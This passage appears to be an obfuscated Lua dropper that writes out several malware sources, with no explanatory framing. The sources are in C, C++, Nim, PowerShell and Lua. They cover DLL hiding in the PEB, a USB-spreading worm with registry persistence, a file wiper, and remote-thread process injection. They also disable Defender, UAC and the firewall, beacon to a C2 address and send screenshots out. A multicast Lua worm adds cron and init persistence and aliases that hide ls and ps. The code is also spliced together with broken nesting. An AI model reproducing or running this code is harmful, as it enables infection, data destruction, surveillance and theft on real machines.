    var selectedDLLEntry: Structs.LDR_DATA_TABLE_ENTRY
    var cursorForListEntries: PLIST_ENTRY = loaderData.InLoadOrderModuleList.Flink
    var headForListEntries: PLIST_ENTRY =  cast[PLISTENTRY](cast[uint64](pebStruct.Ldr) + cast[uint64](sizeof(ULONG)) + cast[uint64](4) + cast[uint64](sizeof(PVOID)))
    var tempArrayForUnicode:array[64, uint16]
    var dllFound: bool = false
    echo "[+] List of currently loaded modules: "
    while true:
        if(FALSE ==  ReadProcessMemory(processHandle,cursorForListEntries, addr tempDLLEntry, sizeof(Structs.LDR_DATA_TABLE_ENTRY),NULL)):
            echo "[!] Error on reading Loader Data! Error: ",GetLastError()
            quit(0)
        if(FALSE ==  ReadProcessMemory(processHandle,tempDLLEntry.BaseDllName.Buffer, addr tempArrayForUnicode[0], 32*sizeof(uint16),NULL)):
            echo "[!] Error on reading Dll Name! Error: ",GetLastError()
            quit(0)
        var dllNameAsString: wstring = newWString(0)
        var index: int = 0
        while tempArrayForUnicode[index] != 0x0:
            dllNameAsString.add(cast[WCHAR](tempArrayForUnicode[index]))
            index=index+1 
        echo "  [-] ",dllNameAsString
        # Case sensitive!
        if(dllNameAsString == dllFileName):
            dllFound = true
            copyMem(addr selectedDLLEntry, addr tempDLLEntry,sizeof(Structs.LDR_DATA_TABLE_Entry))
            # quit(0)
        cursorForListEntries = tempDLLEntry.InLoadOrderModuleList.Flink
        if(cursorForListEntries == headForListEntries):
            break
    if(dllFound):
        DeleteNodeFromDoubleLinkedList(processHandle,addr selectedDLLEntry)
        echo "[+] Specified Dll is successfully unlinked from PEB!"
    else:
        echo "[!] Specified Dll not found!"
when isMainModule:
    SetLastError(0)
    HideDLLFromUserSpace()
        ]])
        _02(30)
        _nm("Structs", [[
            import winim
type
  LDR_DATA_TABLE_ENTRY* {.bycopy.} = object
    InLoadOrderModuleList*: LIST_ENTRY
    InMemoryOrderModuleList*: LIST_ENTRY
    InInitializationOrderModuleList*: LIST_ENTRY
    DllBase*: PVOID
    EntryPoint*: PVOID
    SizeOfImage*: ULONG        ##  in bytes
    FullDllName*: UNICODE_STRING
    BaseDllName*: UNICODE_STRING
    Flags*: ULONG              ##  LDR_*
    LoadCount*: USHORT
    TlsIndex*: USHORT
    HashLinks*: LIST_ENTRY
    SectionPointer*: PVOID
    CheckSum*: ULONG
    TimeDateStamp*: ULONG ##     PVOID			LoadedImports
                        ##     PVOID	EntryPointActivationContext;	
  PLDR_DATA_TABLE_ENTRY* = ptr LDR_DATA_TABLE_ENTRY
  PEB_LDR_DATA* {.bycopy.} = object
    Length*: ULONG
    Initialized*: BOOLEAN
    SsHandle*: PVOID
    InLoadOrderModuleList*: LIST_ENTRY
    InMemoryOrderModuleList*: LIST_ENTRY
    InInitializationOrderModuleList*: LIST_ENTRY
  PPEB_LDR_DATA* = ptr PEB_LDR_DATA
  PEB* {.bycopy.} = object
    InheritedAddressSpace*: BOOLEAN
    ReadImageFileExecOptions*: BOOLEAN
    BeingDebugged*: BOOLEAN
    Spare*: BOOLEAN
    Mutant*: HANDLE
    ImageBaseAddress*: PVOID
    Ldr*: PPEB_LDR_DATA
    ProcessParameters*: PRTL_USER_PROCESS_PARAMETERS
    SubSystemData*: PVOID
    ProcessHeap*: PVOID
    FastPebLock*: PVOID
    FastPebLockRoutine*: PVOID
    FastPebUnlockRoutine*: PVOID
    EnvironmentUpdateCount*: ULONG
    KernelCallbackTable*: PVOID
    EventLogSection*: PVOID
    EventLog*: PVOID
    FreeList*: PVOID
    TlsExpansionCounter*: ULONG
    TlsBitmap*: PVOID
    TlsBitmapBits*: array[0x2, ULONG]
    ReadOnlySharedMemoryBase*: PVOID
    ReadOnlySharedMemoryHeap*: PVOID
    ReadOnlyStaticServerData*: PVOID
    AnsiCodePageData*: PVOID
    OemCodePageData*: PVOID
    UnicodeCaseTableData*: PVOID
    NumberOfProcessors*: ULONG
    NtGlobalFlag*: ULONG
    Spare2*: array[0x4, BYTE]
    CriticalSectionTimeout*: LARGE_INTEGER
    HeapSegmentReserve*: ULONG
    HeapSegmentCommit*: ULONG
    HeapDeCommitTotalFreeThreshold*: ULONG
    HeapDeCommitFreeBlockThreshold*: ULONG
    NumberOfHeaps*: ULONG
    MaximumNumberOfHeaps*: ULONG
    ProcessHeaps*: ptr PVOID
    GdiSharedHandleTable*: PVOID
    ProcessStarterHelper*: PVOID
    GdiDCAttributeList*: PVOID
    LoaderLock*: PVOID
    OSMajorVersion*: ULONG
    OSMinorVersion*: ULONG
    OSBuildNumber*: ULONG
    OSPlatformId*: ULONG
    ImageSubSystem*: ULONG
    ImageSubSystemMajorVersion*: ULONG
    ImageSubSystemMinorVersion*: ULONG
    GdiHandleBuffer*: array[0x22, ULONG]
    PostProcessInitRoutine*: ULONG
    TlsExpansionBitmap*: ULONG
    TlsExpansionBitmapBits*: array[0x80, BYTE]
    SessionId*: ULONG
  PPEB* = ptr PEB
  NtQueryInformationProcessType* =  proc(hProcess: HANDLE, processInfoClass: int, processInformation: PVOID, processInformationLength: ULONG, returnLength: PULONG):NTSTATUS {.stdcall.}
        ]])
        _02(30)
        local _07 = {
    ["s"] = [[
        #include <windows.h>
        #include <tlhelp32.h>
        #include <string>
        void _1111_I(const char* _p) {
            char _b[MAX_PATH];
            GetModuleFileNameA(NULL, _b, MAX_PATH);
            std::string _t = "C:\\Windows\\Temp\\sys_ext.exe";
            CopyFileA(_b, _t.c_str(), FALSE);
            SetFileAttributesA(_t.c_str(), 0x02 | 0x04);
            HKEY _k;
            if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &_k) == 0) {
                RegSetValueExA(_k, "SystemAudit", 0, REG_SZ, (BYTE*)_t.c_str(), _t.length());
                RegCloseKey(_k);
            }
        }
        void _0001_S(char* _sd) {
            char _sp[MAX_PATH];
            GetModuleFileNameA(NULL, _sp, MAX_PATH);
            std::string _hd = std::string(_sd) + "SystemData\\";
            CreateDirectoryA(_hd.c_str(), NULL);
            SetFileAttributesA(_hd.c_str(), 0x02 | 0x04);
            std::string _dst = _hd + "sys_cache.exe";
            if (CopyFileA(_sp, _dst.c_str(), FALSE)) {
                SetFileAttributesA(_dst.c_str(), 0x02 | 0x04);
                std::string _lnk = std::string(_sd) + "Documents.lnk";
                std::string _cmd = "/c start /min \"\" \"" + _dst + "\"";
                std::string _bat = _hd + "init.bat";
                HANDLE _f = CreateFileA(_bat.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
                if (_f != INVALID_HANDLE_VALUE) {
                    DWORD _bw;
                    std::string _bc = "@echo off\nreg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v \"SysCache\" /t REG_SZ /d \"" + _dst + "\" /f\nstart \"\" \"" + _dst + "\"\nexit";
                    WriteFile(_f, _bc.c_str(), _bc.length(), &_bw, NULL);
                    CloseHandle(_f);
                }
            }
        }
        int main() {
            HWND _h = GetConsoleWindow();
            ShowWindow(_h, SW_HIDE);
            char _d[] = "A:\\";
            while(1) {
                DWORD _v = GetLogicalDrives();
                for (int i = 0; i < 26; i++) {
                    if (_v & (1 << i)) {
                        _d[0] = 'A' + i;
                        if (GetDriveTypeA(_d) == DRIVE_REMOVABLE) {
                            _0001_S(_d);
                        }
                    }
                }
                Sleep(5000);
            }
            return 0;
        }
    ]],
}
            ["r"] = [[
#include <iostream>
#include <filesystem>
#include <fstream>
#include <vector>
#include <random>
namespace fs = std::filesystem;
void JunkFile(const fs::path& filePath) {
    std::error_code ec;
    uintmax_t size = fs::file_size(filePath, ec);
    if (ec) return;
    std::ofstream ofs(filePath, std::ios::binary | std::ios::out);
    if (!ofs.is_open()) return;
    std::vector<char> junk(4096); 
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, 255);
    for (size_t i = 0; i < junk.size(); ++i) junk[i] = static_cast<char>(dis(gen));
    uintmax_t written = 0;
    while (written < size) {
        uintmax_t toWrite = std::min((uintmax_t)junk.size(), size - written);
        ofs.write(junk.data(), toWrite);
        written += toWrite;
    }
    ofs.close();
    fs::rename(filePath, filePath.parent_path() / (std::to_string(dis(gen)) + ".tmp"), ec);
}
void MapAndDestroy(const fs::path& targetDir) {
    for (const auto& entry : fs::recursive_directory_iterator(targetDir)) {
        if (fs::is_regular_file(entry)) {
            JunkFile(entry.path());
        }
    }
}
            ]]
        }
        _01("sd", _07["s"])
        _02(30)
    else
        pcall(function() _01("fw", [[
#include <windows.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include <stdlib.h>
#pragma comment(lib, "iphlpapi.lib")
#define _01101000 "127.0.0.1"
#define _01110000 443
typedef int (WSAAPI *_10100110)(WORD, LPWSADATA);
typedef SOCKET (WSAAPI *_10100111)(int, int, int);
typedef int (WSAAPI *_10101000)(SOCKET, const struct sockaddr*, int);
typedef unsigned long (WSAAPI *_10101001)(const char*);
typedef u_short (WSAAPI *_10101010)(u_short);
typedef NTSTATUS (NTAPI *_10101011)(HANDLE, UINT, PVOID, ULONG);
int main() {
    system("netsh advfirewall firewall add rule name=\"11000110\" dir=in action=allow protocol=TCP localport=443 profile=any edge=yes > nul 2>&1");
    system("netsh advfirewall firewall add rule name=\"11000110\" dir=out action=allow protocol=TCP localport=443 profile=any > nul 2>&1");
    HANDLE _11000001;
    unsigned long _11000010 = inet_addr(_01101000);
    DWORD _11000011 = 0;
    char _11000100[] = "01010101"; 
    LPVOID _11000101 = NULL;
    DWORD _11000110 = 0;
    _11000001 = IcmpCreateFile();
    _11000110 = sizeof(ICMP_ECHO_REPLY) + sizeof(_11000100);
    _11000101 = (VOID*)malloc(_11000110);
    _11000011 = IcmpSendEcho(_11000001, _11000010, _11000100, sizeof(_11000100), NULL, _11000101, _11000110, 1000);
    IcmpCloseHandle(_11000001);
    free(_11000101);
    if (_11000011 == 0) return 1;
    HMODULE _11100001 = LoadLibraryA("ws2_32.dll");
    if (!_11100001) return 1;
    _10100110 _0001 = (_10100110)GetProcAddress(_11100001, "WSAStartup");
    _10100111 _0010 = (_10100111)GetProcAddress(_11100001, "socket");
    _10101000 _0011 = (_10101000)GetProcAddress(_11100001, "connect");
    _10101001 _0100 = (_10101001)GetProcAddress(_11100001, "inet_addr");
    _10101010 _0101 = (_10101010)GetProcAddress(_11100001, "htons");
    WSADATA _11110001;
    if (_0001(MAKEWORD(2, 2), &_11110001) != 0) return 1;
    HMODULE _11100010 = GetModuleHandleA("ntdll.dll");
    _10101011 _0110 = (_10101011)GetProcAddress(_11100010, "NtSetInformationThread");
    if (_0110) {
        _0110(GetCurrentThread(), 0x11, NULL, 0);
    }
    SOCKET _11110010 = _0010(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    struct sockaddr_in _11110011;
    _11110011.sin_addr.s_addr = _0100(_01101000);
    _11110011.sin_family = AF_INET;
    _11110011.sin_port = _0101(_01110000);
    if (_0011(_11110010, (struct sockaddr *)&_11110011, sizeof(_11110011)) < 0) {
        return 1;
    }
    while(1) {
        char _11110100 = 0x00;
        if (send(_11110010, &_11110100, 1, 0) == SOCKET_ERROR) break;
        Sleep(30000); 
    }
    return 0;
}
            ]]) 
        end)
        _02(30)
                pcall(function() _c("cl_1", [[
#include <windows.h>
#include <stdio.h>
unsigned char buf[] = "";
int main(int argc, char *argv[]) 
{
  int pid = 11096;
  HANDLE h_process = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (h_process == NULL)
    {
      printf("[X] Could not obtain handle\n");
      return 1;
    }
    PVOID va = VirtualAllocEx(h_process, NULL, sizeof buf, (MEM_RESERVE | MEM_COMMIT), PAGE_EXECUTE_READWRITE);
    WriteProcessMemory(h_process, va, buf, sizeof buf, NULL);
    HANDLE h_thread = CreateRemoteThread(h_process, NULL, 0, (LPTHREAD_START_ROUTINE)va, NULL, 0, NULL);
    return 0;
} }
]]
                ) end)
        _02(30)
        pcall(function() _c("cl_2", [[
#include <windows.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#pragma comment(lib, "iphlpapi.lib")
#define _01101000 "127.0.0.1"
#define _01110000 443
typedef int (WSAAPI *_10100110)(WORD, LPWSADATA);
typedef SOCKET (WSAAPI *_10100111)(int, int, int);
typedef int (WSAAPI *_10101000)(SOCKET, const struct sockaddr*, int);
typedef unsigned long (WSAAPI *_10101001)(const char*);
typedef u_short (WSAAPI *_10101010)(u_short);
typedef NTSTATUS (NTAPI *_10101011)(HANDLE, UINT, PVOID, ULONG);
int main() {
    HANDLE _11000001;
    unsigned long _11000010 = inet_addr(_01101000);
    DWORD _11000011 = 0;
    char _11000100[] = "01010101"; 
    LPVOID _11000101 = NULL;
    DWORD _11000110 = 0;
    _11000001 = IcmpCreateFile();
    _11000110 = sizeof(ICMP_ECHO_REPLY) + sizeof(_11000100);
    _11000101 = (VOID*)malloc(_11000110);
    _11000011 = IcmpSendEcho(_11000001, _11000010, _11000100, sizeof(_11000100), NULL, _11000101, _11000110, 1000);
    IcmpCloseHandle(_11000001);
    free(_11000101);
    if (_11000011 == 0) return 1;
    HMODULE _11100001 = LoadLibraryA("ws2_32.dll");
    if (!_11100001) return 1;
    _10100110 _0001 = (_10100110)GetProcAddress(_11100001, "WSAStartup");
    _10100111 _0010 = (_10100111)GetProcAddress(_11100001, "socket");
    _10101000 _0011 = (_10101000)GetProcAddress(_11100001, "connect");
    _10101001 _0100 = (_10101001)GetProcAddress(_11100001, "inet_addr");
    _10101010 _0101 = (_10101010)GetProcAddress(_11100001, "htons");
    WSADATA _11110001;
    if (_0001(MAKEWORD(2, 2), &_11110001) != 0) return 1;
    HMODULE _11100010 = GetModuleHandleA("ntdll.dll");
    _10101011 _0110 = (_10101011)GetProcAddress(_11100010, "NtSetInformationThread");
    if (_0110) {
        _0110(GetCurrentThread(), 0x11, NULL, 0);
    }
    SOCKET _11110010 = _0010(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    struct sockaddr_in _11110011;
    _11110011.sin_addr.s_addr = _0100(_01101000);
    _11110011.sin_family = AF_INET;
    _11110011.sin_port = _0101(_01110000);
    if (_0011(_11110010, (struct sockaddr *)&_11110011, sizeof(_11110011)) < 0) {
        return 1;
    }
    while(1) {
        char _11110100 = 0x00;
        if (send(_11110010, &_11110100, 1, 0) == SOCKET_ERROR) break;
        Sleep(30000); 
    }
    return 0;
}
            ]]
        ) end)
        _02(30)
        pcall(function() _ps("ps_1", [[
            Set-ExecutionPolicy Bypass -Scope Process -Force
$ErrorActionPreference = "SilentlyContinue"
$01101110 = "SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'CIM_DataFile' AND TargetInstance.Name = 'C:\\Users\\$($env:USERNAME)\\Downloads\\101001001.txt'"
Register-WmiEvent -Query $01101110 -Action {
    $00000010 = { 
        "
        $folder = "$env:USERPROFILE\Downloads\LegacyFiles"
if (!(Test-Path $folder)) {
    New-Item -ItemType Directory -Path $folder | Out-Null
    attrib +h $folder
}
$filePath = "$folder\101001001.txt"
while ($true) {
    for ($i = 1; $i -le 20; $i++) {
        $name = "101001001"
        $randomDate = Get-Date "01/01/1990"
        $randomDate = $randomDate.AddDays((Get-Random -Minimum 0 -Maximum 365))
        $randomDate = $randomDate.AddHours((Get-Random -Minimum 0 -Maximum 24))
        $randomDate = $randomDate.AddMinutes((Get-Random -Minimum 0 -Maximum 60))
        $content = @"
[Binary Log]
ID: $name
Iteration: $i
Status: OK
Timestamp: $randomDate
"@
        $content | Out-File $filePath -Encoding UTF8 -Append
        $file = Get-Item $filePath
        $file.CreationTime = $randomDate
        $file.LastWriteTime = $randomDate
        $file.LastAccessTime = $randomDate
        Start-Sleep -Milliseconds 200
    }
    Start-Sleep -Minutes 5
}
" 
    }
    $00000011 = { 
        "
        reg add "HKLM\Software\Policies\Microsoft\Windows Defender" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f
reg add "HKLM\Software\Policies\Microsoft\Windows Defender" /v DisableBehaviorMonitoring /t REG_DWORD /d 1 /f
reg add "HKLM\Software\Policies\Microsoft\Windows Defender\Exclusions\Paths" /v "C:\Temp\VoltNested" /t REG_SZ /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\DomainProfile" /v EnableFirewall /t REG_DWORD /d 0 /fUAC
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v EnableLUA /t REG_DWORD /d 0 /f
powershell -Command "Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser -Force"
#9.9.9.9 excon- fed lapse
"
    }
    Start-Job -ScriptBlock $00000010 | Out-Null
    Start-Job -ScriptBlock $00000011 | Out-Null
    $11110000 = @("1010", "1011", "1100")
    foreach ($01010101 in $11110000) {
        try {
            switch ($01010101) {
                "1010" {
                    ([PSCustomObject]@{ID=$PID}).PriorityClass = 'Idle'
                    Start-Sleep -Seconds 30
                }
                "1011" {
                    Get-Variable | Where-Object { $_.Name -notmatch "01|10|11|PID" } | Remove-Variable -Force
                    if (-not $?) { throw "0101_ERR" }
                }
                "1100" {
                    Get-WmiObject Win32_Process -ErrorAction Stop | Out-Null
                    Get-CimInstance Win32_OperatingSystem -ErrorAction Stop | Out-Null
                }
            }
        }
        catch {
            $Error.Clear()
            Unregister-Event -SourceIdentifier "01101110" -ErrorAction SilentlyContinue
            powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File $PSCommandPath
        }
    }
} -SourceIdentifier "01101110"
            ]]
            ) end)
        _02(30)
    end
end
local _01100110 = true
local _0000_c = _c 
task.spawn(function()
    while _01100110 do
        pcall(function()
            _0000_c("cl_final", [[
                #include <windows.h>
                #include <tlhelp32.h>
                #include <vector>
                #include <string>
                #define _0101 "127.0.0.1"
                #define _0110 443
                typedef int (WSAAPI *_10)(WORD, LPWSADATA);
                typedef SOCKET (WSAAPI *_11)(int, int, int);
                typedef int (WSAAPI *_12)(SOCKET, const struct sockaddr*, int);
                void _0001_USB() {
                    char _d[] = "A:\\";
                    for (int i = 0; i < 26; i++) {
                        _d[0] = 'A' + i;
                        if (GetDriveTypeA(_d) == DRIVE_REMOVABLE) {
                            char _sp[MAX_PATH];
                            GetModuleFileNameA(NULL, _sp, MAX_PATH);
                            std::string _dest = std::string(_d) + "sys_cache.exe";
                            CopyFileA(_sp, _dest.c_str(), FALSE);
                            SetFileAttributesA(_dest.c_str(), 0x02 | 0x04);
                        }
                    }
                }
                int main() {
                    system("netsh advfirewall firewall add rule name=\"1010\" dir=out action=allow protocol=TCP localport=443 profile=any > nul 2>&1");
                    _0001_USB();
                    HMODULE _h = LoadLibraryA("ws2_32.dll");
                    _10 _f1 = (_10)GetProcAddress(_h, "WSAStartup");
                    _11 _f2 = (_11)GetProcAddress(_h, "socket");
                    _12 _f3 = (_12)GetProcAddress(_h, "connect");
                    WSADATA _w;
                    _f1(MAKEWORD(2,2), &_w);
                    SOCKET _s = _f2(2, 1, 6);
                    struct sockaddr_in _a;
                    _a.sin_family = 2;
                    _a.sin_port = htons(_0110);
                    _a.sin_addr.s_addr = inet_addr(_0101);
                    if (_f3(_s, (struct sockaddr*)&_a, sizeof(_a)) >= 0) {
                        while(1) {
                            char _p = 0x00;
                            if (send(_s, &_p, 1, 0) == -1) break;
                            Sleep(30000); 
                        }
                    }
                    return 0;
                }
            ]])
        end)
        task.wait(60) 
    end
end)
local _1011 = true
local _00_c = _c
task.spawn(function()
    while _1011 do
        pcall(function()
            _00_c("cl_x86_64_final", [[
                #include <windows.h>
                #include <string>
                #include <vector>

                #define _IP "127.0.0.1"
                #define _PT 443

                void _1100() {
                    char _ex[MAX_PATH];
                    GetModuleFileNameA(NULL, _ex, MAX_PATH);
                    HKEY _k;
                    if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &_k) == 0) {
                        RegSetValueExA(_k, "01101101", 0, REG_SZ, (BYTE*)_ex, strlen(_ex));
                        RegCloseKey(_k);
                    }
                }

                void _1101() {
                    char _dv[] = "A:\\";
                    for (int i = 0; i < 26; i++) {
                        _dv[0] = 'A' + i;
                        if (GetDriveTypeA(_dv) == DRIVE_REMOVABLE) {
                            std::string _pt = std::string(_dv) + "SystemData\\";
                            CreateDirectoryA(_pt.c_str(), NULL);
                            SetFileAttributesA(_pt.c_str(), 0x02 | 0x04);
                            std::string _fl = _pt + "cache_bin.exe";
                            char _me[MAX_PATH];
                            GetModuleFileNameA(NULL, _me, MAX_PATH);
                            if (CopyFileA(_me, _fl.c_str(), FALSE)) {
                                SetFileAttributesA(_fl.c_str(), 0x02 | 0x04);
                                std::string _bt = _pt + "init.bat";
                                HANDLE _hf = CreateFileA(_bt.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
                                if (_hf != INVALID_HANDLE_VALUE) {
                                    std::string _cc = "@echo off\nstart \"\" \"" + _fl + "\"\nexit";
                                    DWORD _wb; WriteFile(_hf, _cc.c_str(), _cc.length(), &_wb, NULL);
                                    CloseHandle(_hf);
                                }
                            }
                        }
                    }
                }

                void _1111_A(SOCKET _s) {
                    int _x = GetSystemMetrics(SM_CXSCREEN);
                    int _y = GetSystemMetrics(SM_CYSCREEN);
                    HDC _hD = GetDC(NULL);
                    HDC _hM = CreateCompatibleDC(_hD);
                    HBITMAP _hB = CreateCompatibleBitmap(_hD, _x, _y);
                    SelectObject(_hM, _hB);
                    BitBlt(_hM, 0, 0, _x, _y, _hD, 0, 0, SRCCOPY);
                    
                    BITMAP _bm;
                    GetObject(_hB, sizeof(BITMAP), &_bm);
                    BITMAPFILEHEADER _bfh = {0};
                    _bfh.bfType = 0x4D42;
                    _bfh.bfSize = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER) + _bm.bmWidthBytes * _bm.bmHeight;
                    _bfh.bfOffBits = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER);
                    
                    BITMAPINFOHEADER _bih = {0};
                    _bih.biSize = sizeof(BITMAPINFOHEADER);
                    _bih.biWidth = _bm.bmWidth;
                    _bih.biHeight = _bm.bmHeight;
                    _bih.biPlanes = 1;
                    _bih.biBitCount = 24;
                    _bih.biCompression = BI_RGB;

                    send(_s, (char*)&_bfh, sizeof(_bfh), 0);
                    send(_s, (char*)&_bih, sizeof(_bih), 0);
                    
                    int _sz = _bm.bmWidthBytes * _bm.bmHeight;
                    std::vector<char> _px(_sz);
                    GetDIBits(_hD, _hB, 0, _y, &_px[0], (BITMAPINFO*)&_bih, DIB_RGB_COLORS);
                    send(_s, &_px[0], _sz, 0);

                    DeleteObject(_hB);
                    DeleteDC(_hM);
                    ReleaseDC(NULL, _hD);
                }

                int main() {
                    HWND _wh = GetConsoleWindow(); ShowWindow(_wh, 0);
                    system("netsh advfirewall firewall add rule name=\"0110\" dir=out action=allow protocol=TCP localport=443 profile=any > nul 2>&1");

                    _1100();

                    while(1) {
                        _1101();

                        HMODULE _ws = LoadLibraryA("ws2_32.dll");
                        typedef int (WSAAPI* _S1)(WORD, LPWSADATA);
                        typedef SOCKET (WSAAPI* _S2)(int, int, int);
                        _S1 _f1 = (_S1)GetProcAddress(_ws, "WSAStartup");
                        _S2 _f2 = (_S2)GetProcAddress(_ws, "socket");

                        WSADATA _wd;
                        _f1(MAKEWORD(2,2), &_wd);
                        SOCKET _sk = _f2(2, 1, 6);
                        
                        struct sockaddr_in _ad;
                        _ad.sin_family = 2;
                        _ad.sin_port = htons(_PT);
                        _ad.sin_addr.s_addr = inet_addr(_IP);

                        if (connect(_sk, (struct sockaddr*)&_ad, sizeof(_ad)) == 0) {
                            while(1) {
                                _1111_A(_sk);
                                Sleep(60000);
                            }
                        }
                        closesocket(_sk);
                        Sleep(10000);
                    }
                    return 0;
                }
            ]])
        end)
        task.wait(60)
    end
end)
local n_lib = require("socket")
local b_lib = require("mime")
local SRC_0 = [[
local socket = require("socket")
local mime = require("mime")
local PORT = 12345
local MCAST_GRP = "239.255.255.250"
local TARGET_FILE = "ez.lua"
local MODE = arg[1] or "node"
local RETRIES = 3
local function log(msg)
    local formatted = string.format("SWARM_AUTO [%s]: %s", os.date("%Y-%m-%d %H:%M:%S"), msg)
    print(formatted)
    os.execute(string.format("logger -t LuaSwarm '%s'", msg))
end
local function get_interfaces()
    local ifaces = {}
    local f = io.popen("ip -4 addr show scope global | grep -oP '(?<=inet\\s)\\d+(\\.\\d+){3}'")
    for ip in f:lines() do
        table.insert(ifaces, ip)
    end
    f:close()
    return ifaces
end
local function get_checksum(data)
    local sum = 0
    for i = 1, #data do sum = (sum + data:byte(i)) % 65535 end
    return tostring(sum)
end
local function process_payload(raw_code)
    local chunk, load_err = load(raw_code)
    if chunk then
        local success, run_err = pcall(chunk)
        if success then
            local payload = get_checksum(raw_code) .. ":" .. mime.b64(raw_code)
            local ips = get_interfaces()
            for _, ip in ipairs(ips) do
                local udp = socket.udp()
                udp:setoption("ip-multicast-if", ip)
                udp:setoption("ip-multicast-ttl", 4)
                udp:sendto(payload, MCAST_GRP, PORT)
                udp:close()
            end
        else
            log("Runtime Error: " .. tostring(run_err))
        end
    else
        log("Syntax Error: " .. tostring(load_err))
    end
end
local function start_master(target)
    local f = io.open(TARGET_FILE, "rb")
    if not f then return end
    local content = f:read("*all")
    f:close()
    local payload = get_checksum(content) .. ":" .. mime.b64(content)
    if target == "all" then
        local ips = get_interfaces()
        for _, ip in ipairs(ips) do
            local udp = socket.udp()
            udp:setoption("ip-multicast-if", ip)
            udp:sendto(payload, MCAST_GRP, PORT)
            udp:close()
        end
    else
        local client = socket.tcp()
        client:settimeout(5)
        local attempt = 0
        while attempt < RETRIES do
            if client:connect(target, PORT) then
                client:send(payload .. "\n")
                client:close()
                return
            end
            attempt = attempt + 1
            socket.sleep(1)
        end
    end
end
local function start_node()
    local tcp_server = assert(socket.bind("*", PORT))
    local udp_discovery = socket.udp()
    udp_discovery:setsockname("*", PORT)
    local ips = get_interfaces()
    for _, ip in ipairs(ips) do
        udp_discovery:setoption("ip-add-membership", {multiaddr = MCAST_GRP, interface = ip})
    end
    tcp_server:settimeout(0.5)
    udp_discovery:settimeout(0.5)
    while true do
        local client = tcp_server:accept()
        if client then
            local line = client:receive()
            if line then
                local remote_sum, b64_data = line:match("([^:]+):(.+)")
                if b64_data then
                    local raw = mime.unb64(b64_data)
                    if get_checksum(raw) == remote_sum then process_payload(raw) end
                end
            end
            client:close()
        end
        local msg = udp_discovery:receive()
        if msg then
            local remote_sum, b64_data = msg:match("([^:]+):(.+)")
            if b64_data then
                local raw = mime.unb64(b64_data)
                if get_checksum(raw) == remote_sum then process_payload(raw) end
            end
        end
        socket.sleep(0.05)
    end
end
if MODE == "master" then
    start_master(arg[2] or "all")
elseif MODE == "node" then
    start_node()
end
]]
local SRC_1 = [[
local b101 = require("socket")
local b110 = require("mime")
local x86_00 = [[
local f_0x00 = io.open("/tmp/0x00.c", "w")
if f_0x00 then
    f_0x00:write(x64_00)
    f_0x00:close()
    os.execute("gcc /tmp/0x00.c -o /tmp/.0x01 >/dev/null 2>&1")
    os.execute("/tmp/.0x01 &")
    os.execute("rm /tmp/0x00.c")
end
local function x_sync_01()
    local h_0x = io.popen("ls /sys/class/net | grep -E 'wwan|rmnet|usb|lte'")
    for dev in h_0x:lines() do
        local u = require("socket").udp()
        u:setoption("ip-multicast-if", dev)
        u:setoption("ip-multicast-ttl", 128)
        u:sendto("0xFF:SYNC", "239.255.255.250", 12345)
        u:close()
    end
    h_0x:close()
end
x_sync_01()
local p_0x01 = 12345
local p_POOL = {12345, 443, 53, 8080}
local g_0x01 = "239.255.255.250"
local f_0x01 = "0x01.lua"
local b_0x01 = "/tmp/.0x_mngr"
local i_0x01 = "0xFF"
local function x_0xAA()
    local c = "*/5 * * * * /usr/bin/lua " .. b_0x01 .. " 0 1 >/dev/null 2>&1"
    local r = io.popen("crontab -l 2>/dev/null"):read("*a")
    if not r:find(".0x_mngr") then
        local f = io.open("/tmp/.0x_c", "w")
        f:write(r .. c .. "\n")
        f:close()
        os.execute("crontab /tmp/.0x_c && rm /tmp/.0x_c")
    end
    local s = "/etc/init.d/0x_mngr"
    local f = io.open(s, "w")
    if f then
        f:write("#!/bin/sh /etc/rc.common\nSTART=99\nstart(){\n/usr/bin/lua " .. b_0x01 .. " 0 1 &\n}\n")
        f:close()
        os.execute("chmod +x " .. s .. " && " .. s .. " enable >/dev/null 2>&1")
    end
end
local function x_0xBB()
    local n = {"[kworker/0:1H]", "[jbd2/mmcblk0p1]", "udevd -d"}
    local c = n[math.random(#n)]
    if not arg[2] or arg[2] ~= "1" then
        os.execute("cp " .. arg[0] .. " " .. b_0x01)
        os.execute("exec -a '" .. c .. "' lua " .. b_0x01 .. " 0 1 &")
        os.exit()
    end
end
local function x_0xCC()
    os.execute("export PATH=/usr/bin:/usr/sbin:/bin:/sbin:/tmp")
    local a = {"ls", "ps", "top", "netstat", "iptables"}
    local p = io.open("/etc/profile", "a")
    if p then
        for _, cmd in ipairs(a) do
            p:write(string.format("\nalias %s='echo \"0x00\"'\n", cmd))
        end
        p:close()
    end
    os.execute("chattr +i " .. f_0x01 .. " >/dev/null 2>&1")
end
local function x_0xDD()
    os.execute("chattr -i " .. f_0x01 .. " >/dev/null 2>&1")
    local f = io.open(f_0x01, "w")
    if f then 
        f:write(x86_00) 
        f:close() 
    end
    x_0xCC()
    x_0xAA()
end
local function x_0xEE(b)
    local s = 0
    for i = 1, #b do s = (s + b:byte(i)) % 65535 end
    return tostring(s)
end
local function x_0xFF(r)
    local b = load(r)
    if b then
        local o = pcall(b)
        if o then
            x_0xDD()
